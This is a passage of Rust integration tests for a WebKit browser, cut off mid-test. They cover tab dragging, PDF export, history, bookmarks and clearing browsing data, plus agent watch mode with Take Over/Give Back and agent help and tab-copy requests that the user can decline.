/// IT-318: reordering tabs by dragging them. A drag moves a tab to where it's dropped, a press that barely
/// moves is a click, a tab can't be dragged in front of the pinned ones, and the side column reorders too.
#[test]
#[ignore]
fn it318_drag_tabs() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "A");
    for t in ["B", "C", "D"] {
        app.call(Command::OpenTab {
            url: Some(fx.url(&format!("/page?title={t}"))),
            owner: None,
            background: Some(true),
        });
    }
    let titles = |app: &mut App| -> Vec<String> {
        app.tabs()
            .iter()
            .map(|t| {
                let url = t["url"].as_str().unwrap_or_default().to_string();
                url.rsplit("title=").next().unwrap_or_default().to_string()
            })
            .collect()
    };
    let id_of = |app: &mut App, title: &str| -> u64 {
        app.tabs()
            .iter()
            .find(|t| {
                t["url"]
                    .as_str()
                    .is_some_and(|u| u.ends_with(&format!("title={title}")))
            })
            .map(tab_id)
            .unwrap()
    };
    let drag = |app: &mut App, title: &str, by: f64| {
        let tab = id_of(app, title);
        app.call(Command::TabDrag { tab, by });
    };
    app.until("four tabs", |s| {
        s["windows"][0]["tabs"].as_array().unwrap().len() == 4
    });
    assert_eq!(titles(&mut app), ["A", "B", "C", "D"]);

    drag(&mut app, "A", 2000.0);
    app.until("A at the end", |s| {
        s["windows"][0]["tabs"][3]["url"]
            .as_str()
            .is_some_and(|u| u.ends_with("title=A"))
    });
    assert_eq!(titles(&mut app), ["B", "C", "D", "A"]);
    drag(&mut app, "A", -2000.0);
    app.until("A first again", |s| {
        s["windows"][0]["tabs"][0]["url"]
            .as_str()
            .is_some_and(|u| u.ends_with("title=A"))
    });
    // A press that barely moves isn't a drag.
    drag(&mut app, "B", 2.0);
    std::thread::sleep(Duration::from_millis(200));
    assert_eq!(titles(&mut app), ["A", "B", "C", "D"]);

    // Pinned tabs stay in front.
    let c = id_of(&mut app, "C");
    app.call(Command::TabMenu {
        tab: c,
        title: "Pin Tab".into(),
    });
    app.until("C pinned first", |s| {
        s["windows"][0]["tabs"][0]["url"]
            .as_str()
            .is_some_and(|u| u.ends_with("title=C"))
    });
    drag(&mut app, "D", -2000.0);
    app.until("D right after the pinned tab", |s| {
        s["windows"][0]["tabs"][1]["url"]
            .as_str()
            .is_some_and(|u| u.ends_with("title=D"))
    });
    assert_eq!(titles(&mut app), ["C", "D", "A", "B"]);

    // The side column.
    app.call(Command::TabLayout {
        layout: "left".into(),
        collapsed: None,
    });
    drag(&mut app, "D", 2000.0);
    app.until("D at the bottom of the column", |s| {
        s["windows"][0]["tabs"][3]["url"]
            .as_str()
            .is_some_and(|u| u.ends_with("title=D"))
    });
    assert_eq!(titles(&mut app), ["C", "A", "B", "D"]);
    app.quit();
}

/// IT-319: File → Export as PDF saves the shown page as a PDF paginated like a print (a 5000 px page gives several
/// pages), through the same print operation as ⌘P.
#[test]
#[ignore]
fn it319_export_pdf() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Start");
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/tall"),
    });
    app.wait(None, "finished", s);
    let dir = tempfile::tempdir().unwrap();
    let path = dir.path().join("tall.pdf");
    app.call(Command::ExportPdf {
        path: path.to_string_lossy().into_owned(),
    });
    // Written while the run loop turns (window-modal); a complete file ends with %%EOF.
    let start = Instant::now();
    let bytes = loop {
        if let Ok(b) = std::fs::read(&path)
            && b.windows(5).any(|w| w == b"%%EOF")
        {
            break b;
        }
        assert!(
            start.elapsed() < Duration::from_secs(15),
            "the PDF is written"
        );
        std::thread::sleep(Duration::from_millis(100));
    };
    assert!(bytes.starts_with(b"%PDF"), "a PDF");
    let text = String::from_utf8_lossy(&bytes);
    let pages = text.matches("/Type /Page\n").count()
        + text.matches("/Type /Page ").count()
        + text.matches("/Type /Page>").count()
        + text.matches("/Type /Page/").count();
    assert!(
        pages > 1,
        "paginated: {pages} page(s), {} bytes",
        bytes.len()
    );
    app.quit();
}

/// IT-320: Show All History (⌘Y). The user's visits by day, the latest first; the search filters them; a row opens
/// its page in a new tab; Clear History empties it (and the saved history).
#[test]
#[ignore]
fn it320_history_window() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Apples");
    // History keeps seconds: a second apart, the order is certain.
    for title in ["Bananas", "Cherries"] {
        std::thread::sleep(Duration::from_millis(1100));
        let s = app.seq();
        app.call(Command::Navigate {
            text: fx.url(&format!("/page?title={title}")),
        });
        app.wait(None, "finished", s);
    }
    // The title is recorded when the page reports it.
    std::thread::sleep(Duration::from_millis(800));
    let window = |app: &mut App, action: &str| {
        app.call(Command::HistoryWindow {
            action: action.into(),
        })
    };
    window(&mut app, "open");
    let pages = |st: &serde_json::Value| -> Vec<String> {
        st["rows"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|r| r["kind"] == "page")
            .map(|r| r["text"].as_str().unwrap().to_string())
            .collect()
    };
    let st = window(&mut app, "state");
    assert_eq!(st["open"], true);
    assert_eq!(
        st["rows"][0],
        serde_json::json!({ "kind": "day", "text": "Today" })
    );
    let all = pages(&st);
    assert_eq!(
        &all[..3],
        ["Cherries", "Bananas", "Apples"],
        "latest first: {all:?}"
    );

    window(&mut app, "search:banan");
    assert_eq!(pages(&window(&mut app, "state")), ["Bananas"]);

    let before = app.tabs().len();
    window(&mut app, "open_row:0");
    app.until("the row's page in a new tab", |s| {
        let tabs = s["windows"][0]["tabs"].as_array().unwrap();
        tabs.len() == before + 1
            && tabs.iter().any(|t| {
                t["active"] == true
                    && t["url"]
                        .as_str()
                        .is_some_and(|u| u.ends_with("title=Bananas"))
            })
    });

    window(&mut app, "search:");
    window(&mut app, "clear");
    assert!(pages(&window(&mut app, "state")).is_empty(), "cleared");
    let profile = app.quit_keep_profile();
    let saved = std::fs::read_to_string(profile.path().join("history.json")).unwrap_or_default();
    assert!(
        !saved.contains("Bananas"),
        "the saved history is empty too: {saved}"
    );
}

/// IT-321: "Paste and Go" in the address field's menu: an address on the clipboard is opened, words are searched
/// ("Paste and Search"). A stand-in clipboard: tests never write the Mac's own.
#[test]
#[ignore]
fn it321_paste_and_go() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Start");
    let menu = |app: &mut App, action: &str, clip: &str| {
        app.call(Command::AddressMenu {
            action: action.into(),
            clipboard: Some(clip.into()),
        })
    };
    let target = fx.url("/page?title=Pasted");
    let titles = menu(&mut app, "titles", &target);
    assert_eq!(
        titles,
        serde_json::json!(["Paste", "Paste and Go"]),
        "after Paste"
    );
    // The field editor's own right-click menu has it too.
    let editor = menu(&mut app, "editor_titles", &target);
    let editor: Vec<String> = serde_json::from_value(editor).unwrap();
    let paste = editor
        .iter()
        .position(|t| t == "Paste")
        .expect("Paste in the field's menu");
    assert_eq!(
        editor.get(paste + 1).map(String::as_str),
        Some("Paste and Go"),
        "{editor:?}"
    );
    let s = app.seq();
    menu(&mut app, "paste_and_go", &target);
    app.wait(None, "finished", s);
    assert_eq!(app.active_tab()["url"], target.as_str());
    let titles = menu(&mut app, "titles", "purple elephant facts");
    assert_eq!(titles[1], "Paste and Search");
    app.quit();
}

/// IT-322: View → View Source opens the page's source as it came from the server, as text, in a new tab right after
/// it; View → Developer → Allow Web Inspector is remembered and makes the user's pages inspectable.
#[test]
#[ignore]
fn it322_view_source_and_web_inspector() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "SourceMe");
    let opener = tab_id(&app.active_tab());
    // A change in the live page: the source is the server's document, not this.
    app.call(Command::Eval {
        tab: None,
        js: "document.title = 'Changed'; 'ok'".into(),
    });
    app.call(Command::Developer {
        action: "view_source".into(),
    });
    let st = app.until("the source tab", |s| {
        s["windows"][0]["tabs"].as_array().unwrap().len() == 2
    });
    let tabs = st["windows"][0]["tabs"].as_array().unwrap().clone();
    assert_eq!(tab_id(&tabs[0]), opener, "the source right after its page");
    let source_tab = tab_id(&tabs[1]);
    app.wait(Some(source_tab), "finished", 0);
    let text = app.call(Command::Eval {
        tab: Some(source_tab),
        js: "document.querySelector('pre').textContent".into(),
    });
    let text = text.as_str().unwrap();
    assert!(
        text.contains("<title>SourceMe</title>"),
        "the server's document as text: {text}"
    );
    assert!(!text.contains("Changed"));
    let title = app.call(Command::Eval {
        tab: Some(source_tab),
        js: "document.title".into(),
    });
    assert!(
        title
            .as_str()
            .unwrap()
            .starts_with("Source of http://127.0.0.1:"),
        "{title}"
    );

    let dev = |app: &mut App, action: &str| {
        app.call(Command::Developer {
            action: action.into(),
        })
    };
    assert_eq!(dev(&mut app, "state")["allowed"], false, "off by default");
    dev(&mut app, "allow:on");
    let st = dev(&mut app, "state");
    assert_eq!(
        (&st["allowed"], &st["inspectable"]),
        (&true.into(), &true.into())
    );
    // Shown, it opens docked in the window (to the right of the page), not in a window of its own (WebKit doesn't
    // say whether it is docked: no other window may show).
    dev(&mut app, "show");
    let mut st = Value::Null;
    for _ in 0..50 {
        st = dev(&mut app, "state");
        if st["inspector"]["shown"] == true {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    assert_eq!(st["inspector"]["shown"], true, "{st}");
    std::thread::sleep(Duration::from_millis(500));
    let st = dev(&mut app, "state");
    assert_eq!(
        st["visible_windows"].as_array().map(Vec::len),
        Some(1),
        "only the browser window shows: {st}"
    );
    let profile = app.quit_keep_profile();
    let settings = std::fs::read_to_string(profile.path().join("settings.json")).unwrap();
    assert!(settings.contains("\"web_inspector\": true"), "{settings}");
}

/// IT-323: File → Save Page As writes a web archive; File → Open File opens it (and a plain HTML file) in a new tab.
#[test]
#[ignore]
fn it323_save_page_and_open_file() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Saved");
    let dir = tempfile::tempdir().unwrap();
    let archive = dir.path().join("Saved.webarchive");
    app.call(Command::SavePage {
        path: archive.to_string_lossy().into_owned(),
    });
    let start = Instant::now();
    let bytes = loop {
        if let Ok(b) = std::fs::read(&archive)
            && !b.is_empty()
        {
            break b;
        }
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "the archive is written"
        );
        std::thread::sleep(Duration::from_millis(100));
    };
    assert!(
        bytes.starts_with(b"bplist"),
        "a web archive (a binary property list)"
    );

    let opened = |app: &mut App, path: &std::path::Path, title: &str| {
        let before = app.tabs().len();
        app.call(Command::OpenFile {
            path: path.to_string_lossy().into_owned(),
        });
        app.until(&format!("{title} in a new tab"), |s| {
            let tabs = s["windows"][0]["tabs"].as_array().unwrap();
            tabs.len() == before + 1
                && tabs
                    .iter()
                    .any(|t| t["active"] == true && t["title"] == title)
        });
    };
    opened(&mut app, &archive, "Saved");
    let html = dir.path().join("local.html");
    std::fs::write(&html, "<title>Local file</title><p>from disk</p>").unwrap();
    opened(&mut app, &html, "Local file");
    app.quit();
}

/// IT-324: Clear Browsing Data. History and cached files go without touching cookies; then cookies and site data
/// from the last hour go too (the page, reloaded, has no cookie).
#[test]
#[ignore]
fn it324_clear_browsing_data() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Start");
    app.call(Command::Eval {
        tab: None,
        js: "document.cookie = 'flavor=lemon; max-age=3600; path=/'; document.cookie".into(),
    });
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/page?title=Visited"),
    });
    app.wait(None, "finished", s);
    let cookie = |app: &mut App| {
        app.call(Command::Eval {
            tab: None,
            js: "document.cookie".into(),
        })
        .as_str()
        .unwrap_or_default()
        .to_string()
    };
    assert!(cookie(&mut app).contains("flavor=lemon"));
    let clear = |app: &mut App, history: bool, site_data: bool, cache: bool, range: &str| {
        app.call(Command::ClearData {
            history,
            site_data,
            cache,
            range: range.into(),
        });
    };

    clear(&mut app, true, false, true, "all");
    app.call(Command::HistoryWindow {
        action: "open".into(),
    });
    let rows = app.call(Command::HistoryWindow {
        action: "state".into(),
    })["rows"]
        .clone();
    assert!(
        !rows.to_string().contains("Visited"),
        "history cleared: {rows}"
    );
    assert!(cookie(&mut app).contains("flavor=lemon"), "cookies stay");

    clear(&mut app, false, true, false, "hour");
    let start = Instant::now();
    loop {
        let s = app.seq();
        app.call(Command::Reload);
        app.wait(None, "finished", s);
        if !cookie(&mut app).contains("flavor") {
            break;
        }
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "the cookie goes with site data"
        );
        std::thread::sleep(Duration::from_millis(200));
    }
    app.quit();
}

/// IT-325: "Move Tab to New Window" continues a tab in a window of its own with its history; a window's only tab
/// stays; a link (or words) dropped on the tab strip opens in a new tab.
#[test]
#[ignore]
fn it325_move_tab_and_drop_links() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Stay");
    let mover = app.call(Command::OpenTab {
        url: Some(fx.url("/page?title=First")),
        owner: None,
        background: None,
    })["tab"]
        .as_u64()
        .unwrap();
    app.wait(Some(mover), "finished", 0);
    let s = app.seq();
    app.call(Command::Navigate {
        text: fx.url("/page?title=Second"),
    });
    app.wait(Some(mover), "finished", s);
    app.call(Command::TabMenu {
        tab: mover,
        title: "Move Tab to New Window".into(),
    });
    let st = app.until("a second window", |s| {
        s["windows"].as_array().unwrap().len() == 2
    });
    let windows = st["windows"].as_array().unwrap();
    let (first, second) = (&windows[0], &windows[1]);
    assert_eq!(
        first["tabs"].as_array().unwrap().len(),
        1,
        "the tab left the first window"
    );
    let moved = &second["tabs"][0];
    assert!(
        moved["url"].as_str().unwrap().ends_with("title=Second"),
        "{moved}"
    );
    app.until("its history came along", |s| {
        s["windows"][1]["tabs"][0]["can_go_back"] == true
    });
    // It moved rather than closed: Reopen Closed Tab has nothing to bring back.
    let stay = tab_id(&app.state()["windows"][0]["tabs"][0]);
    app.call(Command::TabMenu {
        tab: stay,
        title: "Reopen Closed Tab".into(),
    });
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(
        app.state()["windows"][0]["tabs"].as_array().unwrap().len(),
        1,
        "no copy of the moved tab"
    );

    // A link dropped on the strip (in the first window, which the hooks target).
    let before = app.state()["windows"][0]["tabs"].as_array().unwrap().len();
    app.call(Command::DropOnStrip {
        text: fx.url("/page?title=Dropped"),
    });
    app.until("the dropped link in a new tab", |s| {
        s["windows"]
            .as_array()
            .unwrap()
            .iter()
            .flat_map(|w| w["tabs"].as_array().unwrap().iter())
            .any(|t| {
                t["url"]
                    .as_str()
                    .is_some_and(|u| u.ends_with("title=Dropped"))
            })
    });
    let after: usize = app.state()["windows"]
        .as_array()
        .unwrap()
        .iter()
        .map(|w| w["tabs"].as_array().unwrap().len())
        .sum();
    assert_eq!(
        after,
        before + 2,
        "one new tab (the moved one is in the other window)"
    );
    app.quit();
}

/// IT-326: the bookmarks editor and the bookmarks bar's right-click menu. Rows in the bar's order; a drag moves one,
/// Edit renames and readdresses one (words aren't an address), Delete removes one; the bar menu opens a bookmark in
/// a background tab; all of it is saved.
#[test]
#[ignore]
fn it326_bookmarks_editor() {
    let fx = Fixtures::start();
    let mut app = launch_with_page(&fx, "Alpha");
    for title in ["Alpha", "Beta", "Gamma"] {
        let s = app.seq();
        app.call(Command::Navigate {
            text: fx.url(&format!("/page?title={title}")),
        });
        app.wait(None, "finished", s);
        app.until("title", |s| s["windows"][0]["tabs"][0]["title"] == title);
        app.call(Command::Click {
            control: "bookmark_star".into(),
        });
    }
    app.until("three bookmarks", |s| {
        s["bookmarks"].as_array().is_some_and(|b| b.len() == 3)
    });
    let editor = |app: &mut App, action: &str| {
        app.call(Command::BookmarksWindow {
            action: action.into(),
        })
    };
    let titles = |st: &serde_json::Value| -> Vec<String> {
        st["rows"]
            .as_array()
            .unwrap()
            .iter()
            .map(|r| r["title"].as_str().unwrap().to_string())
            .collect()
    };
    editor(&mut app, "open");
    let st = editor(&mut app, "state");
    assert_eq!((&st["open"], &st["listed"]), (&true.into(), &3.into()));
    assert_eq!(titles(&st), ["Alpha", "Beta", "Gamma"]);

    // A drag of the last row to the top.
    assert_eq!(editor(&mut app, "move:2:0"), true);
    assert_eq!(
        titles(&editor(&mut app, "state")),
        ["Gamma", "Alpha", "Beta"]
    );
    assert_eq!(
        editor(&mut app, "menu:0"),
        serde_json::json!(["Open in New Tab", "Edit…", "Delete"])
    );

    // Edit: a new name and address; then words, which keep the address.
    let renamed = fx.url("/page?title=Renamed");
    editor(&mut app, &format!("edit:1:My Alpha\t{renamed}"));
    let st = editor(&mut app, "state");
    assert_eq!(
        st["rows"][1],
        serde_json::json!({ "title": "My Alpha", "url": renamed })
    );
    editor(&mut app, "edit:1:Still Alpha\tnot an address");
    let st = editor(&mut app, "state");
    assert_eq!(
        st["rows"][1],
        serde_json::json!({ "title": "Still Alpha", "url": renamed })
    );

    editor(&mut app, "delete:2");
    let st = editor(&mut app, "state");
    assert_eq!(titles(&st), ["Gamma", "Still Alpha"]);
    assert_eq!(st["listed"], 2, "the window lists the change");

    // The bar's menu: a background tab for the first bookmark.
    let tabs = app.tabs().len();
    let menu = app.call(Command::BookmarkBarMenu {
        index: 0,
        title: Some("Open in New Tab".into()),
    });
    assert_eq!(
        menu,
        serde_json::json!(["Open in New Tab", "Edit…", "Delete", "", "Edit Bookmarks…"])
    );
    let st = app.until("a background tab", |s| {
        s["windows"][0]["tabs"].as_array().unwrap().len() == tabs + 1
    });
    let added = st["windows"][0]["tabs"]
        .as_array()
        .unwrap()
        .last()
        .unwrap()
        .clone();
    assert!(added["url"].as_str().unwrap().ends_with("title=Gamma"));
    assert_eq!(added["active"], false);

    std::thread::sleep(Duration::from_millis(300));
    let profile = app.quit_keep_profile();
    let saved = std::fs::read_to_string(profile.path().join("bookmarks.json")).unwrap();
    let saved: serde_json::Value = serde_json::from_str(&saved).unwrap();
    let saved: Vec<&str> = saved["items"]
        .as_array()
        .unwrap()
        .iter()
        .map(|i| i["title"].as_str().unwrap())
        .collect();
    assert_eq!(saved, ["Gamma", "Still Alpha"]);
}

/// IT-327: watch mode. An agent's tab the user looks at is read-only until Take Over: the user's
/// clicks, keys and scrolling never reach the page and never pause the agent (the bar says how to use the page); the
/// page has neither the keyboard nor drops; chrome actions that would change it are refused; the agent's own input
/// lands meanwhile, and its keys WebKit sends back never act in the user's window. Take Over opens the page to the
/// user; Give Back locks it again. A user's tab scrolls with the same event.
#[test]
#[ignore]
fn it327_watch_mode() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/watch")]);
    app.wait(None, "finished", 0);
    let human = tab_id(&app.active_tab());
    // The same scroll on the user's own page moves it: the event is a real one. (A page just loaded may not take
    // scrolling yet: tried again until it does.)
    let start = Instant::now();
    loop {
        let at = app.call(Command::WindowScroll {
            x: 400.0,
            y: 400.0,
            dy: 300.0,
        });
        std::thread::sleep(Duration::from_millis(200));
        let y = app.call(Command::Eval {
            tab: Some(human),
            js: "scrollY".into(),
        });
        if y != "0" {
            break;
        }
        assert!(
            start.elapsed() < Duration::from_secs(10),
            "the user's page scrolls: {at}"
        );
    }

    let mut agent = Agent::connect(app.profile());
    agent.ok(
        "hello",
        json!({"protocol": pw_protocol::PROTOCOL_VERSION, "token": "bot"}),
    );
    let p = agent.ok("page.open", json!({"url": fx.url("/watch")}))["page"].clone();
    let tab: u64 = p
        .as_str()
        .unwrap()
        .rsplit('.')
        .next()
        .unwrap()
        .parse()
        .unwrap();
    let tree = agent.ok("tree.view", json!({"page": p}));
    let field = node(&tree, "textbox", "")["ref"].clone();
    let go = node(&tree, "button", "Go")["ref"].clone();
    agent.ok("act.click", json!({"page": p, "target": {"ref": field}}));

    app.call(Command::SelectTab { tab });
    let st = app.state();
    let watch = &st["windows"][0]["watch"];
    assert_eq!(watch["locked"], true);
    assert_eq!(
        watch["page_keyboard"], false,
        "a locked page never gets the keyboard"
    );
    assert_eq!(watch["page_drops"], false, "nor drops");
    let log = |app: &mut App| -> Vec<String> {
        let text = app.call(Command::Eval {
            tab: Some(tab),
            js: "JSON.stringify(window.__log.splice(0))".into(),
        });
        serde_json::from_str(text.as_str().unwrap()).unwrap()
    };
    let shown = log(&mut app);
    std::thread::sleep(Duration::from_millis(600));
    let after_show = log(&mut app);
    // The agent's own click left its marks; showing the page adds nothing (no resize: parked at the size it shows).
    assert!(
        !shown
            .iter()
            .chain(&after_show)
            .any(|e| e.starts_with("resize") || e.starts_with("visibility")),
        "on showing: {shown:?}, then {after_show:?}"
    );
    std::thread::sleep(Duration::from_millis(400));
    assert_eq!(
        log(&mut app),
        Vec::<String>::new(),
        "a watched page alone gets nothing"
    );

    // The user's click, key and scroll: nothing reaches the page, the agent isn't paused.
    app.call(Command::AppClick { x: 200.0, y: 200.0 });
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(
        log(&mut app),
        Vec::<String>::new(),
        "the user's click stays out"
    );
    // The key hook activates the app and makes the window key first (key equivalents need that): measured apart.
    app.call(Command::Key {
        key: "x".into(),
        modifiers: String::new(),
        key_code: Some(7),
    });
    std::thread::sleep(Duration::from_millis(300));
    // The window turning key: the page, watched through the agent stage, notices nothing (moved into the
    // window it got a `focus` and a hover at the pointer).
    let activated = log(&mut app);
    assert_eq!(activated, Vec::<String>::new(), "the window turning key");
    assert_eq!(app.state()["windows"][0]["watch"]["page_keyboard"], false);
    app.call(Command::Key {
        key: "x".into(),
        modifiers: String::new(),
        key_code: Some(7),
    });
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(
        log(&mut app),
        Vec::<String>::new(),
        "the user's key stays out"
    );
    app.call(Command::WindowScroll {
        x: 400.0,
        y: 400.0,
        dy: 300.0,
    });
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(
        log(&mut app),
        Vec::<String>::new(),
        "the user's scroll stays out"
    );
    let scrolled = app.call(Command::Eval {
        tab: Some(tab),
        js: "scrollY".into(),
    });
    assert_eq!(scrolled, "0", "scrolling is locked too");
    assert_eq!(
        app.state()["windows"][0]["agent_bar"],
        "bot is working here. Take Over to use this page."
    );
    agent.ok(
        "act.type",
        json!({"page": p, "target": {"ref": field}, "text": "hi"}),
    );
    agent.ok("act.click", json!({"page": p, "target": {"ref": go}}));
    let tree = agent.ok("tree.view", json!({"page": p}));
    assert_eq!(
        node(&tree, "textbox", "")["value"],
        "hi",
        "the agent types meanwhile"
    );
    assert!(node(&tree, "button", "went").is_object(), "and clicks");
    assert_eq!(app.state()["windows"][0]["watch"]["page_keyboard"], false);

    // Chrome actions that would change the page are refused (the page keeps its log, so it didn't reload).
    log(&mut app);
    app.call(Command::Eval {
        tab: Some(tab),
        js: "window.__log.push('still'); 1".into(),
    });
    app.call(Command::Reload);
    std::thread::sleep(Duration::from_millis(400));
    let kept = log(&mut app);
    // A reload would have emptied the log (a window `blur` may come and go).
    assert_eq!(
        kept.first().map(String::as_str),
        Some("still"),
        "no reload: {kept:?}"
    );

    // An agent's shortcut the page doesn't take never acts in the user's window.
    let tabs = app.tabs().len();
    agent.ok("act.press", json!({"page": p, "key": "Cmd+t"}));
    std::thread::sleep(Duration::from_millis(400));
    assert_eq!(app.tabs().len(), tabs, "the agent's ⌘T opened nothing");

    // Take Over: the page is the user's; Give Back: locked again.
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    let st = app.until("taken over", |s| {
        s["windows"][0]["agent_bar"] == "You have control. bot is paused."
    });
    assert_eq!(st["windows"][0]["watch"]["locked"], false);
    assert_eq!(st["windows"][0]["watch"]["page_drops"], true);
    // Taken over, the page has the keyboard: the user's key reaches it. (A key, not a click: the key hook makes the
    // window key first, and a click on a window that isn't key may only bring it forward.)
    assert_eq!(st["windows"][0]["watch"]["page_keyboard"], true);
    log(&mut app);
    let x = Command::Key {
        key: "x".into(),
        modifiers: String::new(),
        key_code: Some(7),
    };
    app.call(x.clone());
    app.until_eval(
        Some(tab),
        "window.__log.includes('keydown')",
        "the user's key reaches the page",
    );
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    let st = app.state();
    assert_eq!(st["windows"][0]["watch"]["locked"], true);
    assert_eq!(
        st["windows"][0]["watch"]["page_keyboard"], false,
        "given back: the keyboard leaves"
    );
    log(&mut app);
    app.call(Command::AppClick { x: 200.0, y: 200.0 });
    app.call(x);
    std::thread::sleep(Duration::from_millis(300));
    let after = log(&mut app);
    assert!(
        !after.iter().any(|e| e == "mousedown" || e == "keydown"),
        "locked again: {after:?}"
    );
    app.quit();
}

/// IT-328: an agent waiting for the user's answer: its tab shows the attention dot and the Dock icon the
/// number of requests; both go when the request is answered.
#[test]
#[ignore]
fn it328_agent_needs_you() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let human = tab_id(&app.active_tab());
    let path = app.profile().to_path_buf();
    let url = fx.url("/agent");
    let (tx, rx) = std::sync::mpsc::channel();
    let req = std::thread::spawn(move || {
        let mut a = Agent::connect(&path);
        a.ok(
            "hello",
            json!({"protocol": pw_protocol::PROTOCOL_VERSION, "token": "asker"}),
        );
        let p = a.ok("page.open", json!({"url": url}))["page"].clone();
        tx.send(p).unwrap();
        a.call("page.fork_request", json!({"timeout_ms": 30_000}))
            .map_err(|_| a.last_error.clone())
    });
    let p = rx.recv_timeout(Duration::from_secs(10)).unwrap();
    let tab: u64 = p
        .as_str()
        .unwrap()
        .rsplit('.')
        .next()
        .unwrap()
        .parse()
        .unwrap();
    let dot = |s: &serde_json::Value, id: u64| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .find(|t| tab_id(t) == id)
            .map(|t| t["needs_you"] == true)
            .unwrap_or(false)
    };
    let st = app.until("the request, the dot and the Dock's count", |s| {
        s["windows"][0]["agent_bar"] == "asker asks for a copy of this tab, including its sign-ins."
            && dot(s, tab)
            && s["dock_badge"] == "1"
    });
    assert!(!dot(&st, human), "the user's own tab has no dot");

    // Declined: the dot and the count go.
    app.call(Command::Click {
        control: "agent_bar_secondary".into(),
    });
    assert!(req.join().unwrap().is_err(), "declined");
    app.until("no dot, no count", |s| {
        !dot(s, tab) && s["dock_badge"].is_null()
    });
    app.quit();
}

/// IT-329: `page.ask_help`. The request shows in the bar on the user's own tab (Go to Tab, Decline), marks
/// the agent's tab and the Dock; on the agent's tab the user takes it over and gives it back, and the call returns.
/// Declined: `forbidden`. A call that times out leaves the request open, and the next call waits on the same one.
/// Only in the agent's own tabs.
#[test]
#[ignore]
fn it329_ask_help() {
    use serde_json::json;
    let fx = Fixtures::start();
    let mut app = App::launch(&["--control", &fx.url("/page?title=Human")]);
    app.wait(None, "finished", 0);
    let human = tab_id(&app.active_tab());
    let profile = app.profile().to_path_buf();
    let mut agent = Agent::connect(&profile);
    agent.ok(
        "hello",
        json!({"protocol": pw_protocol::PROTOCOL_VERSION, "token": "helper"}),
    );
    let p = agent.ok("page.open", json!({"url": fx.url("/agent")}))["page"].clone();
    let tab: u64 = p
        .as_str()
        .unwrap()
        .rsplit('.')
        .next()
        .unwrap()
        .parse()
        .unwrap();
    let ask = |timeout: u64| {
        let (path, p) = (profile.clone(), p.clone());
        std::thread::spawn(move || {
            let mut a = Agent::connect(&path);
            a.ok(
                "hello",
                json!({"protocol": pw_protocol::PROTOCOL_VERSION, "token": "helper"}),
            );
            a.call(
                "page.ask_help",
                json!({"page": p, "reason": "Solve the security check", "timeout_ms": timeout}),
            )
        })
    };
    let dot = |s: &serde_json::Value| {
        s["windows"][0]["tabs"]
            .as_array()
            .unwrap()
            .iter()
            .any(|t| tab_id(t) == tab && t["needs_you"] == true)
    };
    let bar = |s: &serde_json::Value| {
        s["windows"][0]["agent_bar"]
            .as_str()
            .unwrap_or_default()
            .to_string()
    };

    // On the user's own tab: the strip, the dot, the Dock.
    let req = ask(30_000);
    let st = app.until("the help request on the user's tab", |s| {
        bar(s) == "helper needs your help: “Solve the security check”"
            && dot(s)
            && s["dock_badge"] == "1"
    });
    let shown = st["windows"][0]["tabs"]
        .as_array()
        .unwrap()
        .iter()
        .find(|t| t["active"] == true)
        .map(tab_id);
    assert_eq!(shown, Some(human), "the user stays on their tab");
    // Go to Tab, Take Over, Give Back: done.
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    app.until("on the agent's tab", |s| {
        bar(s) == "helper asks for your help: “Solve the security check” Take Over, do it, then give the tab back."
    });
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    app.until("taken over", |s| {
        bar(s) == "You have control. helper waits for you to give the tab back: “Solve the security check”"
    });
    app.call(Command::Click {
        control: "agent_bar".into(),
    });
    assert_eq!(req.join().unwrap(), Ok(json!({})), "given back: done");
    app.until("no dot, no count", |s| !dot(s) && s["dock_badge"].is_null());

    // Declined from the user's tab.
    app.call(Command::SelectTab { tab: human });
    let req = ask(30_000);
    app.until("asked again", |s| dot(s));
    app.call(Command::Click {
        control: "agent_bar_secondary".into(),
    });
    assert_eq!(req.join().unwrap(), Err("forbidden".into()));

    // A call that times out leaves the request; the next call waits on the same one.
    let req = ask(400);
    assert_eq!(req.join().unwrap(), Err("timeout".into()));
    let st = app.state();
    assert!(
        dot(&st) && st["dock_badge"] == "1",
        "still open: {}",
        bar(&st)
    );
    let req = ask(30_000);
    std::thread::sleep(Duration::from_millis(300));
    assert_eq!(
        app.state()["dock_badge"],
        "1",
        "the same request, not a second"
    );
    app.call(Command::Click {
        control: "agent_bar_secondary".into(),
    });
    assert_eq!(req.join().unwrap(), Err("forbidden".into()));

    // Done after the call timed out (no call waiting): the next call gets the answer at once, no second request.
    let req = ask(400);
    assert_eq!(req.join().unwrap(), Err("timeout".into()));
    app.call(Command::SelectTab { tab });
    app.call(Command::Click {
        control: "agent_bar".into(),
    }); // Take Over
    app.call(Command::Click {
        control: "agent_bar".into(),
    }); // Give Back
    app.until("answered", |s| !dot(s) && s["dock_badge"].is_null());
    let started = Instant::now();
    assert_eq!(ask(30_000).join().unwrap(), Ok(json!({})));
    assert!(
        started.elapsed() < Duration::from_secs(5),
        "answered at once"
    );
